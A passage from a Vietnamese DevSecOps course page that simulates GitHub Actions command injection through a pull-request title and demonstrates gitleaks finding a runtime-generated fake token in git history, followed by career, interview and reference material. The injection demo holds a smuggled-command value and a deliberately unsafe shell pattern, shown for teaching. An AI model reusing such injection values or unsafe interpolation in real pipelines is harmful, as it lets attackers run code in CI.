const unsafe = 'echo "PR title is &#36;{{ github.event.pull_request.title }}"'.replace('&#36;{{ github.event.pull_request.title }}', () =&gt; title);
console.log('MÔ PHỎNG (không phải GitHub Actions thật) — quy tắc theo docs.github.com/en/actions/reference/security/secure-use');
console.log('--- unsafe: expression pasted into the script ---');
process.stdout.write(execFileSync('sh', ['-c', unsafe], { encoding: 'utf8' }));
console.log('--- safe: value passed through env ---');
process.stdout.write(execFileSync('sh', ['-c', 'echo "PR title is $TITLE"'], { encoding: 'utf8', env: { PATH: process.env.PATH, TITLE: title } }));</code></pre>
<div class="out">MÔ PHỎNG (không phải GitHub Actions thật) — quy tắc theo docs.github.com/en/actions/reference/security/secure-use
--- unsafe: expression pasted into the script ---
PR title is hi
INJECTED: this command came from the PR title
--- safe: value passed through env ---
PR title is hi"; echo "INJECTED: this command came from the PR title</div>
<p>Ở bản không an toàn, tiêu đề đóng dấu nháy rồi biến thành lệnh thứ hai. Ở bản an toàn nó chỉ là chữ. Mô phỏng chỉ chép quy tắc thay chuỗi; không có runner (máy chạy job), token hay quyền. Học sâu: <a href="/courses/devsecops/learn?lessonSlug=dso-8-4-tiem-lenh">bài 8.4</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-3-1-ranh-gioi">GitHub Actions 3.1</a>.</p>
<h3>Chạy thử từng bước: mật khẩu đã xoá vẫn còn nguyên</h3>
<p>Lỗi hay gặp nhất của nhóm sinh viên (nghĩ tới nhóm SWP391 của bạn): ai đó commit một khoá, phát hiện ra, xoá dòng đó, commit lại. Giống viết mật khẩu két lên bảng tin công ty rồi lau đi — ai chụp ảnh rồi thì vẫn còn. <strong>gitleaks</strong> là máy quét bí mật. Cài theo trang GitHub chính thức của nó.</p>
<p><code>04-gitleaks.mjs</code> dựng một kho vứt đi, bịa một token giả <em>ngay lúc chạy</em> (nên trang bài này không chứa chuỗi nào giống token), commit, xoá, rồi quét hai lần:</p>
<pre><code class="language-javascript">// gitleaks THẬT quét một kho git tạm. Bí mật giả được ghép chuỗi LÚC CHẠY.
import fs from 'node:fs';
import { randomBytes } from 'node:crypto';
import { execFileSync, spawnSync } from 'node:child_process';
const dir = 'tmp/dso08-leak';
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(dir, { recursive: true });
const git = (...a) =&gt; execFileSync('git', ['-C', dir, '-c', 'user.name=demo', '-c', 'user.email=demo@example.invalid', '-c', 'commit.gpgsign=false', ...a], { encoding: 'utf8' });

const abc = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
const fake = 'gh' + 'p_' + [...randomBytes(36)].map((b) =&gt; abc[b % abc.length]).join('');

git('init', '-q');
fs.writeFileSync(&#96;&#36;{dir}/config.js&#96;, &#96;export const token = "&#36;{fake}";&#92;n&#96;);
git('add', '.'); git('commit', '-qm', 'add config');
fs.writeFileSync(&#96;&#36;{dir}/config.js&#96;, 'export const token = process.env.API_TOKEN;&#92;n');
git('add', '.'); git('commit', '-qm', 'remove token from code');

const scan = (args, label) =&gt; {
  const r = spawnSync('gitleaks', [...args, '--no-banner', '--no-color', '--redact', '--verbose', dir], { encoding: 'utf8' });
  const text = (r.stdout + r.stderr).replace(/&#92;x1b&#92;[[0-9;]*m/g, '');
  console.log(&#96;$ gitleaks &#36;{args.join(' ')} --no-banner --no-color --redact --verbose &#36;{dir}  # &#36;{label}&#96;);
  console.log(text.split('&#92;n').filter((l) =&gt; /^(Finding|Secret|RuleID|File|Line):|INF|WRN/.test(l.trim()) || /(INF|WRN)/.test(l)).join('&#92;n'));
  console.log('exit code:', r.status);
};
scan(['dir'], 'current files');
scan(['git'], 'whole history');</code></pre>
<p>Giờ chạy thử. Làm đúng thứ tự: tạo thư mục, <strong>lưu hai tệp vào đó</strong> (<code>03-doi-tag.mjs</code> ở mục tj-actions, <code>04-gitleaks.mjs</code> ngay trên), rồi mới gọi <code>node</code>. Nếu gặp <code>Cannot find module</code> thì tệp chưa nằm trong thư mục bạn đang đứng.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Tạo thư mục</span><span class="lz-d"><code>mkdir dso-lab &amp;&amp; cd dso-lab</code></span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Lưu hai tệp</span><span class="lz-d">Cả hai nằm trong <code>dso-lab</code>.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Chạy</span><span class="lz-d"><code>node</code> kèm tên tệp.</span></div></div>
<pre><code class="language-bash">mkdir dso-lab &amp;&amp; cd dso-lab
node -v        # 22+
git --version
gitleaks version
# DỪNG ở đây: lưu 03-doi-tag.mjs và 04-gitleaks.mjs vào thư mục dso-lab này
ls             # 03-doi-tag.mjs  04-gitleaks.mjs
node 03-doi-tag.mjs
node 04-gitleaks.mjs</code></pre>
<p>Output dưới đây là của <code>04-gitleaks.mjs</code>:</p>
<div class="out">$ gitleaks dir --no-banner --no-color --redact --verbose tmp/dso08-leak  # current files
1:19PM INF scanned ~44 bytes (44 bytes) in 1.68ms
1:19PM INF no leaks found
exit code: 0
$ gitleaks git --no-banner --no-color --redact --verbose tmp/dso08-leak  # whole history
Finding:     REDACTED
Secret:      REDACTED
RuleID:      github-pat
File:        config.js
Line:        1
1:19PM INF 2 commits scanned.
1:19PM INF scanned ~109 bytes (109 bytes) in 36.8ms
1:19PM WRN leaks found: 1
exit code: 1</div>
<p><code>gitleaks dir</code> nhìn các tệp hiện tại: sạch. <code>gitleaks git</code> đọc lịch sử: lộ. Exit code (mã thoát) 1 chính là thứ làm một bước pipeline đỏ. Output chép từ một lần chạy trên máy soạn (macOS arm64, Node 26.8.1, gitleaks 8.30.1); thời gian trên máy bạn sẽ khác.</p>
<div class="callout warn"><p><strong>Thứ tự rất quan trọng:</strong> thu hồi/xoay bí mật TRƯỚC, dọn lịch sử sau. Xoá commit không gọi lại được các bản sao, fork và cache. Cách mổ lịch sử: <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>; kịch bản xử lý: <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">bài 2.5</a>.</p></div>
<h3>Chi phí sửa theo giai đoạn: vì sao sớm thì rẻ</h3>
<p>Bạn có thể gặp biểu đồ nói lỗi lên production đắt “gấp 100 lần”. Chúng tôi không kiểm được hệ số đó từ nguồn nào đọc được, nên đừng trích nó khi phỏng vấn. Cái chứng minh được là <em>danh sách việc</em> cứ dài ra. Lấy ví dụ một khoá bị lộ:</p>
<table><thead><tr><th>Bắt được lúc</th><th>Việc phải làm</th><th>Ai bị kéo vào</th></tr></thead><tbody><tr><td>Trước khi commit</td><td>Chuyển giá trị sang biến môi trường.</td><td>Mình bạn</td></tr>
<tr><td>Sau khi push</td><td>Thu hồi và cấp khoá mới, cập nhật mọi nơi đang dùng, xem log sử dụng, rồi dọn lịch sử.</td><td>Bạn, người vận hành máy chủ</td></tr>
<tr><td>Sau khi đã bị lợi dụng</td><td>Tất cả việc trên, cộng điều tra chúng đã làm gì, khôi phục dữ liệu, thông báo cho người bị ảnh hưởng theo luật và hợp đồng.</td><td>Cả đội, quản lý, có thể cả khách hàng</td></tr></tbody></table>
<p>Muốn nói bằng con số thì phải bày giả định ra để người khác sửa được:</p>
<pre><code class="language-text">GIẢ ĐỊNH (số tự đặt để tính thử — thay bằng số của đội bạn):
  bắt ở pre-commit : 1 người  x   5 phút  =    5 phút-người
  bắt sau khi push : 2 người  x  45 phút  =   90 phút-người
  bắt khi đã bị lợi dụng : 4 người x 480 phút = 1920 phút-người</code></pre>
<h3>Khoá này liên quan thế nào tới những gì bạn đã học</h3>
<table><thead><tr><th>Khoá</th><th>Khoá đó dạy</th><th>Khoá này thêm</th></tr></thead><tbody><tr><td><a href="/courses/web-security">Bảo mật web</a></td><td>Lỗ hổng trong ứng dụng (injection, XSS, phân quyền).</td><td>Công cụ tự tìm chúng ở mỗi thay đổi.</td></tr>
<tr><td><a href="/courses/github-actions">GitHub Actions</a></td><td>CI, che bí mật, OIDC, chuỗi cung ứng cơ bản (chương 14).</td><td>Cả một đường ống bảo mật: cổng chặn, phân loại, chính sách, đo lường.</td></tr>
<tr><td><a href="/courses/docker">Docker</a></td><td>Ảnh container; quét và SBOM cơ bản ở <a href="/courses/docker/learn?lessonSlug=dk-6-5-quet-chuoi-cung-ung">6.5</a>.</td><td>Cổng chặn và quét lại ảnh đã phát hành.</td></tr>
<tr><td><a href="/courses/git">Git</a> · <a href="/courses/authentication">Xác thực</a></td><td>Quản lý phiên bản, gỡ bí mật khỏi lịch sử; danh tính và token.</td><td>Hook ngăn từ đầu; danh tính của pipeline.</td></tr>
<tr><td><a href="/courses/infrastructure-as-code">Infrastructure as Code</a> (đang soạn)</td><td>Mô tả máy chủ bằng tệp.</td><td>Quét các tệp đó và áp chính sách lên bản kế hoạch (plan).</td></tr>
<tr><td><a href="/courses/jenkins-gitlab-ci">Jenkins &amp; GitLab CI</a> (đang soạn)</td><td>Các hệ CI khác.</td><td>Cùng các cổng đó, khác cú pháp.</td></tr>
<tr><td><a href="/courses/cloud-container-security">Bảo mật Cloud &amp; Container</a> (khung)</td><td>Bảo mật lúc chạy trên cloud và Kubernetes.</td><td>Chỉ phần nằm trong pipeline.</td></tr>
<tr><td><a href="/courses/threat-modeling">Threat Modeling</a> (khung) · <a href="/courses/kubernetes">Kubernetes</a> (đang soạn)</td><td>Thiết kế chống mối đe doạ; admission (cửa duyệt) của cụm.</td><td>Chỉ mô hình đe doạ của chính pipeline.</td></tr></tbody></table>
<h3>Cần biết gì trước khi bắt đầu</h3>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Bắt buộc</span><span class="lz-v"><a href="/courses/git">Git</a> (commit, nhánh, pull request) và một ngôn ngữ backend — Node.js hoặc Java.</span></div>
<div class="lz-layer"><span class="lz-k">Nên có</span><span class="lz-v"><a href="/courses/linux-bash">Linux &amp; Bash</a>, <a href="/courses/docker">Docker</a> cơ bản, <a href="/courses/github-actions">GitHub Actions</a> cơ bản.</span></div>
<div class="lz-layer"><span class="lz-k">Giúp rất nhiều</span><span class="lz-v"><a href="/courses/web-security">Bảo mật web</a> (bắt đầu từ <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">bài mở đầu</a>) và <a href="/courses/testing">Kiểm thử</a>.</span></div>
<div class="lz-layer"><span class="lz-k">Công cụ</span><span class="lz-v">Node.js 22 trở lên, Git, gitleaks, actionlint. Dựng lab đầy đủ ở <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">bài 0.1</a>.</span></div></div>
<h3>Học xong làm được gì, và công việc nào cần</h3>
<ul><li>Đưa kiểm bí mật, mã, phụ thuộc, ảnh và IaC vào pipeline, và quyết định cái nào được quyền chặn.</li><li>Đọc một cảnh báo, xét nó có chạm tới được và có gấp không, rồi đóng nó kèm bằng chứng.</li><li>Sinh SBOM, ký sản phẩm build, kiểm chữ ký trước khi deploy.</li><li>Siết workflow: quyền tối thiểu, action ghim, thông tin xác thực sống ngắn.</li></ul>
<p>Vị trí dùng tới: Intern/Junior DevOps có ý thức bảo mật (mục tiêu thực tế đầu tiên của bạn), kỹ sư DevSecOps hoặc AppSec (bảo mật ứng dụng), và <em>security champion</em> — lập trình viên làm đầu mối bảo mật của đội. Tên chứng chỉ nên biết: CompTIA Security+, GitHub Advanced Security, CKS (Certified Kubernetes Security Specialist). Không cái nào thay được một kho mã cho thấy bạn đã làm. Chi tiết vị trí và lộ trình: <a href="/courses/devsecops/learn?lessonSlug=dso-0-9-bat-dau-hoc-xong">bài 0.9</a>.</p>
<h3>Tổ chức lớn có làm thật không?</h3>
<p>Hai ví dụ do chính tổ chức đó mô tả. Microsoft công bố SDL của mình và cho biết đó là phần bắt buộc trong cách họ phát triển phần mềm. Google viết tài liệu về <strong>Binary Authorization for Borg</strong> (Borg là hệ thống nội bộ chạy các dịch vụ): phần mềm chạy thật phải được review và duyệt trước khi triển khai; bước build sinh provenance; và Borg chỉ khởi chạy job thoả chính sách của dịch vụ đó. Để ý hình dạng: review mã → build kiểm chứng được → ghi nguồn gốc → soát ở cửa. Đó chính là chương 7 và 9 ở quy mô rất lớn.</p>
<p>Với công ty khác, kể cả công ty outsourcing, đừng đoán họ dùng công cụ gì. Ở dự án khách hàng, thường checklist bảo mật của khách quyết định.</p>
<h3>Ở công ty làm thế nào</h3>
<table><thead><tr><th>Cách làm</th><th>Nghĩa là gì</th><th>Intern làm gì</th></tr></thead><tbody><tr><td>Security champion</td><td>Mỗi đội có một người làm đầu mối bảo mật.</td><td>Hỏi người đó trước khi bỏ qua một cảnh báo.</td></tr>
<tr><td>Chặn ít, còn lại cảnh báo</td><td>Chỉ lỗi nghiêm trọng mới phát sinh được quyền chặn merge hoặc phát hành.</td><td>Đọc check đỏ; đừng chỉ bấm chạy lại.</td></tr>
<tr><td>Ngoại lệ có hạn</td><td>Rủi ro tạm chấp nhận phải có lý do, người duyệt và ngày hết hạn.</td><td>Không tắt quy tắc mà không ghi vì sao.</td></tr>
<tr><td>Hạn vá (SLA)</td><td>Thời gian được phép để sửa phụ thuộc mức nghiêm trọng.</td><td>Biết hạn ghi trên ticket của mình.</td></tr>
<tr><td>Quyền tối thiểu</td><td>Pipeline chỉ nhận <code>permissions</code> nó cần; action ghim SHA; mỗi job một runner mới.</td><td>Khởi đầu từ <code>contents: read</code>.</td></tr>
<tr><td>Không khoá sống lâu</td><td>OIDC: job chứng minh danh tính rồi nhận thông tin xác thực sống ngắn. Xem <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">GitHub Actions 6.3</a>.</td><td>Đừng tự dán khoá cloud vào cài đặt kho khi chưa hỏi.</td></tr>
<tr><td>Bằng chứng</td><td>SBOM, chữ ký, kết quả quét lưu theo từng bản phát hành, dùng cho đợt đánh giá ISO 27001 hoặc SOC 2 mà khách có thể yêu cầu.</td><td>Giữ lại artifact; đừng xoá báo cáo cũ.</td></tr></tbody></table>
<p><strong>Nếu máy quét chặn một bản vá khẩn lúc 11 giờ đêm thì sao?</strong> Đừng xoá bước quét. Đi theo đường ngoại lệ đã viết sẵn: người có thẩm quyền duyệt, lý do được ghi lại, ngoại lệ tự hết hạn. Đội chưa có đường đó thì đó là thứ đầu tiên nên đề xuất.</p>
<h3>cuongthai.com hôm nay, và khi nào một VPS + script vẫn đủ</h3>
<p>Hiện trạng: một VPS chạy Docker Compose; ảnh build ở máy nhà rồi đẩy lên GHCR (kho ảnh của GitHub); GitHub Actions chạy lint và typecheck, cùng một job theo lịch hằng tuần để dọn đĩa VPS; deploy bằng script <code>deploy-nha.sh</code>; bí mật nằm trong tệp <code>.env</code> trên VPS.</p>
<table><thead><tr><th>Câu hỏi chuỗi cung ứng</th><th>Trong hiện trạng mô tả ở trên</th><th>Nên thêm trước</th></tr></thead><tbody><tr><td>Job dọn đĩa hằng tuần cầm quyền gì vào VPS?</td><td>Nó chạy trên GitHub nhưng tác động lên máy chủ, nên phải có một đường vào. Mô tả không nói là đường nào.</td><td>Kiểm nó dùng khoá gì, được chạy lệnh gì; thu hẹp còn đúng việc dọn đĩa.</td></tr>
<tr><td>Khoá có thể bị commit không?</td><td>Không có bước quét bí mật nào được liệt kê.</td><td>gitleaks làm hook và chạy trong CI — rẻ, đáng nhất.</td></tr>
<tr><td>Ảnh đang chạy chứa phiên bản nào?</td><td>Không bước nào sinh bảng thành phần.</td><td>Lưu một SBOM theo mỗi lần deploy.</td></tr>
<tr><td>Ảnh trên VPS có đúng là ảnh đã build?</td><td>VPS kéo từ registry; không liệt kê bước kiểm chữ ký.</td><td>Deploy theo digest (mã băm của ảnh); ký số tính sau.</td></tr>
<tr><td>Máy build có nằm trong mô hình đe doạ?</td><td>Là máy ở nhà có quyền đẩy ảnh.</td><td>Viết ra: ai dùng được, nó giữ khoá nào.</td></tr></tbody></table>
<div class="note-ct">Chuyện thật của chính trang này (10/10/2026): chạy test ở máy cá nhân với khoá lưu trữ R2 thật làm rác test nằm trên bucket production (phải dọn tay 98 tệp), và một lượt chạy tự động gửi email báo cáo thật ra ngoài, gây hàng chục thư bị trả về từ địa chỉ giả. Cách sửa: “hộp cát” cho lưu trữ và email khi không phải production. Đó không phải tấn công, nhưng cùng một gốc: một tiến trình cầm nhiều quyền thật hơn việc nó cần.</div>
<p>Smoke-test (kiểm nhanh) sau deploy của trang chỉ bắt route hỏng, không phải kiểm bảo mật. Một người, một VPS: bạn chưa cần admission controller (cửa duyệt của cụm Kubernetes) hay nền tảng quản lý lỗ hổng. Bắt đầu bằng quét bí mật, cập nhật phụ thuộc và quyền tối thiểu; thêm ký số và chính sách khi có thêm người hoặc khách hàng có thể ảnh hưởng thứ được đưa lên máy chủ.</p>
<h3>Dự án xuyên suốt khoá: “Đường ống an toàn cho LabFlow”</h3>
<p>LabFlow là đề tài mẫu xuyên nhiều khoá: đặt phòng lab, mượn thiết bị, thu dữ liệu IoT, trợ lý AI. Bạn dựng đường ống bảo mật cho nó, mỗi chương một <strong>mốc</strong>.</p>
<table><thead><tr><th>Mốc</th><th>Sản phẩm nộp</th></tr></thead><tbody><tr><td>0</td><td>Mô hình đe doạ của đường ống.</td></tr>
<tr><td>1</td><td>Bản đồ cổng theo giai đoạn.</td></tr>
<tr><td>2</td><td>gitleaks pre-commit, quét lịch sử, kịch bản thu hồi.</td></tr>
<tr><td>3</td><td>SAST với quy tắc tự viết cho lỗi của chính LabFlow.</td></tr>
<tr><td>4</td><td>SCA và chính sách cập nhật.</td></tr>
<tr><td>5</td><td>Quét ảnh, IaC, Dockerfile.</td></tr>
<tr><td>6</td><td>DAST trên môi trường tạm.</td></tr>
<tr><td>7</td><td>SBOM, chữ ký, provenance.</td></tr>
<tr><td>8</td><td>Siết workflow: permissions, SHA, OIDC.</td></tr>
<tr><td>9</td><td>Policy as code.</td></tr>
<tr><td>10</td><td>Quy trình vá và chỉ số.</td></tr>
<tr><td>11</td><td>Ráp thành pipeline đầy đủ cho LabFlow và một backend Node.js.</td></tr>
<tr><td>12</td><td>Hồ sơ và bài viết để đi phỏng vấn.</td></tr></tbody></table>
<p>Muốn đề tài riêng? Chọn một:</p>
<ul><li>API bán hàng bằng Express + Prisma.</li><li>Đồ án nhóm SWP391 của bạn (thống nhất với nhóm trước).</li><li>Dịch vụ thư viện hoặc đặt lịch khám bằng Spring Boot.</li><li>Backend cho app di động môn MMA301.</li><li>Blog hoặc trang cá nhân bạn deploy lên VPS.</li><li>Tự chọn: ______ (cần có kho Git, ít nhất một phụ thuộc và chạy được).</li></ul>
<div class="callout ok"><p><strong>Hãy đăng ký đề tài dự án cuối khoá của bạn:</strong> ghi tên, kho mã và ba thứ đáng bảo vệ trong đó. Chỉ quét hoặc tấn công thử hệ thống của chính bạn hoặc được phép bằng văn bản.</p></div>
<h3>Học trước, học kèm, học sau</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Học trước</div><div class="lz-nsub"><a href="/courses/git">Git</a> → <a href="/courses/linux-bash">Linux &amp; Bash</a> → <a href="/courses/docker">Docker</a> → <a href="/courses/github-actions">GitHub Actions</a></div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Học kèm</div><div class="lz-nsub"><a href="/courses/web-security">Bảo mật web</a>, <a href="/courses/authentication">Xác thực</a>, <a href="/courses/infrastructure-as-code">Infrastructure as Code</a></div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Học sau</div><div class="lz-nsub"><a href="/courses/cloud-container-security">Bảo mật Cloud &amp; Container</a>, <a href="/courses/threat-modeling">Threat Modeling</a>, <a href="/courses/incident-response">Ứng phó sự cố</a> (các khoá này đang soạn)</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Lộ trình</div><div class="lz-nsub"><a href="/roadmap/devops">Lộ trình DevOps</a> · <a href="/roadmap/cyber-security">Lộ trình an ninh mạng</a></div></div></div></div>
<h3>Phỏng vấn viên sẽ hỏi</h3>
<h4>Intern/Fresher — SAST khác DAST thế nào?</h4><ul><li><strong>Trả lời mẫu:</strong> SAST đọc mã nguồn mà không chạy; DAST gửi request vào ứng dụng đang chạy từ bên ngoài.</li><li><strong>Hỏi tiếp “vì sao”:</strong> Vì sao dùng cả hai? SAST thấy đường đi trong mã và chỉ ra dòng nhưng hay báo giả; DAST thấy cấu hình thật nhưng chỉ phần nó chạm tới được.</li><li><strong>Lỗi hay gặp:</strong> “DAST là SAST xịn hơn”, hoặc quên SCA mới lo phần mã của người khác.</li></ul>
<h4>Intern/Fresher — Lỡ commit khoá API, bạn làm gì, theo thứ tự?</h4><ul><li><strong>Trả lời mẫu:</strong> Thu hồi/xoay khoá, báo người phụ trách, xem log sử dụng, dọn lịch sử nếu còn cần, thêm cổng chặn để không tái diễn.</li><li><strong>Hỏi tiếp “vì sao”:</strong> Vì sao viết lại lịch sử không đủ? Bản clone, fork, cache có thể đã giữ nó.</li><li><strong>Lỗi hay gặp:</strong> Mở đầu bằng “em xoá commit”.</li></ul>
<h4>1–2 năm — Giải thích vụ Codecov hoặc xz-utils và cách giảm rủi ro.</h4><ul><li><strong>Trả lời mẫu:</strong> Codecov: script tải về bị sửa, gửi biến môi trường CI ra ngoài; ghim và kiểm thứ tải về, mỗi bước chỉ được bí mật nó cần, lộ thì xoay. xz: cửa hậu trong bản phát hành gốc; ghim phiên bản, chờ trước khi nâng, giữ SBOM, build lại nhanh.</li><li><strong>Hỏi tiếp “vì sao”:</strong> Vì sao checksum lấy từ cùng máy chủ là yếu? Kẻ sửa được tệp thì sửa được cả checksum.</li><li><strong>Lỗi hay gặp:</strong> “Máy quét sẽ bắt được.” Cửa hậu chưa ai biết thì chưa nằm trong cơ sở dữ liệu nào.</li></ul>
<h4>3+ năm — Vì sao ghim action theo SHA, cái giá là gì? SBOM để làm gì?</h4><ul><li><strong>Trả lời mẫu:</strong> Tag dời được, SHA của commit chỉ đúng một nội dung cố định. Cái giá: phải có công cụ hoặc lịch để nâng cấp. SBOM giúp tìm bản phát hành nào chứa một thành phần khi có lỗ hổng mới.</li><li><strong>Hỏi tiếp “vì sao”:</strong> Vì sao sản phẩm đã ký vẫn có thể độc? Ký diễn ra sau build; build bị chiếm thì vẫn được ký.</li><li><strong>Lỗi hay gặp:</strong> Cho rằng ghim SHA hay SBOM tự nó làm phần mềm an toàn.</li></ul>
<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol><li>Tạo thư mục <code>dso-lab</code>, lưu <code>03-doi-tag.mjs</code> và <code>04-gitleaks.mjs</code> trong bài, chạy cả hai bằng <code>node</code>.</li><li>Trong <code>04-gitleaks.mjs</code>, bỏ commit thứ hai (hai dòng sau <code>add config</code>) rồi chạy lại: giải thích vì sao giờ cả hai lần quét đều báo token.</li><li>Lưu <code>pr-unsafe.yml</code> và <code>pr-safe.yml</code>, chạy <code>actionlint</code> cho từng tệp.</li><li>Đứng ở gốc một kho CỦA BẠN, chạy <code>gitleaks git --redact --verbose .</code>. Với mỗi phát hiện, đọc <code>RuleID</code> (loại bí mật), <code>File</code> (tệp), <code>Line</code> (dòng) và <code>Commit</code>. Nếu là bí mật thật, xoay nó trước tiên.</li><li>Mốc 0: vẽ đường đi từ laptop tới máy chủ của dự án bạn, đánh dấu ai đổi được từng mắt xích và bí mật nào nằm ở đó.</li></ol><p><strong>Đạt khi:</strong> bạn thấy <code>uses @SHA runs : echo "list changed files"</code>, lần quét lịch sử kết thúc bằng <code>leaks found: 1</code>, actionlint chỉ kêu ở tệp không an toàn, và bản vẽ có ít nhất năm mắt xích.</p></div>
<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">DevSecOps (phát triển – bảo mật – vận hành)</span><span class="v">Kiểm bảo mật cài sẵn trong dây chuyền DevOps, mọi người cùng chịu trách nhiệm.</span></div>
<div class="kv"><span class="k">Shift-left (dịch sang trái)</span><span class="v">Dời bước kiểm sớm hơn, không bỏ bước ở sau.</span></div>
<div class="kv"><span class="k">Supply-chain attack (tấn công chuỗi cung ứng)</span><span class="v">Đầu độc một mắt xích để mọi người phía sau nhận phải.</span></div>
<div class="kv"><span class="k">CVE (mã lỗ hổng công khai)</span><span class="v">Mã định danh cho một lỗ hổng.</span></div>
<div class="kv"><span class="k">SBOM (bảng thành phần phần mềm)</span><span class="v">Danh sách thành phần bên trong một phần mềm.</span></div>
<div class="kv"><span class="k">Provenance (chứng nhận nguồn gốc)</span><span class="v">Bản ghi ai build ra sản phẩm, từ cái gì, bằng cách nào.</span></div>
<div class="kv"><span class="k">Rotate (xoay bí mật)</span><span class="v">Thay giá trị mới và làm giá trị cũ vô dụng.</span></div>
<div class="kv"><span class="k">False positive (báo động giả)</span><span class="v">Cảnh báo về thứ không phải vấn đề thật.</span></div></div>
<h3>📌 Tóm tắt</h3>
<ul><li>DevSecOps là bảo mật của mọi người, làm sớm và tự động, vòng việc kết thúc bằng bản sửa đã kiểm lại.</li><li>Mốc nhớ được: Microsoft SDL 2004, DevOps khoảng 2009, NIST SSDF tháng 2/2022.</li><li>Pipeline giữ bí mật và quyền phát hành nên là mục tiêu: SolarWinds, Codecov, Ultralytics, tj-actions.</li><li>Chữ ký chứng minh không bị đổi sau khi ký; không chứng minh build đàng hoàng.</li><li>Tag dời được còn SHA thì không; bí mật đã xoá vẫn nằm trong lịch sử, nên xoay trước.</li><li>Bắt đầu nhỏ: quét bí mật, quyền tối thiểu, biết mình đang phụ thuộc gì.</li></ul>
<h3>📚 Tài liệu đầy đủ</h3>
<p>Sách (chỉ ghi tên và tác giả): <em>Alice and Bob Learn Application Security</em> — Tanya Janca; <em>The DevOps Handbook</em> — Gene Kim, Jez Humble, Patrick Debois, John Willis. Trang chính thức:</p>
<a class="link-card" href="https://owasp.org/www-project-devsecops-guideline/" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">OWASP DevSecOps Guideline</span><span class="lc-sub">Cách dựng và vận hành đường ống giao phần mềm an toàn.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10</span><span class="lc-sub">Các nhóm rủi ro phổ biến của ứng dụng web.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-samm/" target="_blank" rel="noopener">
  <span class="lc-ico">📈</span>
  <span class="lc-body"><span class="lc-title">OWASP SAMM</span><span class="lc-sub">Mô hình trưởng thành: đo đội đang ở đâu.</span></span>
</a>
<a class="link-card" href="https://csrc.nist.gov/pubs/sp/800/218/final" target="_blank" rel="noopener">
  <span class="lc-ico">🏛️</span>
  <span class="lc-body"><span class="lc-title">NIST SP 800-218 (SSDF 1.1)</span><span class="lc-sub">Danh mục việc phát triển phần mềm an toàn, tháng 2/2022.</span></span>
</a>
<a class="link-card" href="https://www.microsoft.com/en-us/securityengineering/sdl/about" target="_blank" rel="noopener">
  <span class="lc-ico">🪟</span>
  <span class="lc-body"><span class="lc-title">Microsoft SDL — About</span><span class="lc-sub">Lịch sử của Security Development Lifecycle.</span></span>
</a>
<a class="link-card" href="https://legacy.devopsdays.org/events/2009-ghent/" target="_blank" rel="noopener">
  <span class="lc-ico">🗓️</span>
  <span class="lc-body"><span class="lc-title">devopsdays Ghent 2009</span><span class="lc-sub">Trang của kỳ devopsdays đầu tiên.</span></span>
</a>
<a class="link-card" href="https://slsa.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">🏭</span>
  <span class="lc-body"><span class="lc-title">SLSA</span><span class="lc-sub">Mức và mối đe doạ chuỗi cung ứng. Bài đọc bản v1.0; hãy xem bản hiện hành trên trang.</span></span>
</a>
<a class="link-card" href="https://docs.cloud.google.com/docs/security/binary-authorization-for-borg" target="_blank" rel="noopener">
  <span class="lc-ico">🏢</span>
  <span class="lc-body"><span class="lc-title">Google — Binary Authorization for Borg</span><span class="lc-sub">Google kiểm mã và bản build trước khi chạy ra sao.</span></span>
</a>
<a class="link-card" href="https://www.crowdstrike.com/en-us/blog/sunspot-malware-technical-analysis/" target="_blank" rel="noopener">
  <span class="lc-ico">🔬</span>
  <span class="lc-body"><span class="lc-title">CrowdStrike — SUNSPOT analysis</span><span class="lc-sub">Phân tích cách mã bị chen vào lúc build SolarWinds.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">📮</span>
  <span class="lc-body"><span class="lc-title">Codecov security update</span><span class="lc-sub">Chính công ty kể lại và khuyến nghị.</span></span>
</a>
<a class="link-card" href="https://logging.apache.org/log4j/2.x/security.html" target="_blank" rel="noopener">
  <span class="lc-ico">🪵</span>
  <span class="lc-body"><span class="lc-title">Apache Log4j security</span><span class="lc-sub">Phiên bản bị ảnh hưởng và bản sửa của từng CVE.</span></span>
</a>
<a class="link-card" href="https://www.openwall.com/lists/oss-security/2024/03/29/4" target="_blank" rel="noopener">
  <span class="lc-ico">✉️</span>
  <span class="lc-body"><span class="lc-title">oss-security: the xz backdoor</span><span class="lc-sub">Thư công bố gốc.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">GHSA-mrrh-fwg8-r2c3 (tj-actions)</span><span class="lc-sub">Phiên bản bị ảnh hưởng và cần xoay gì.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
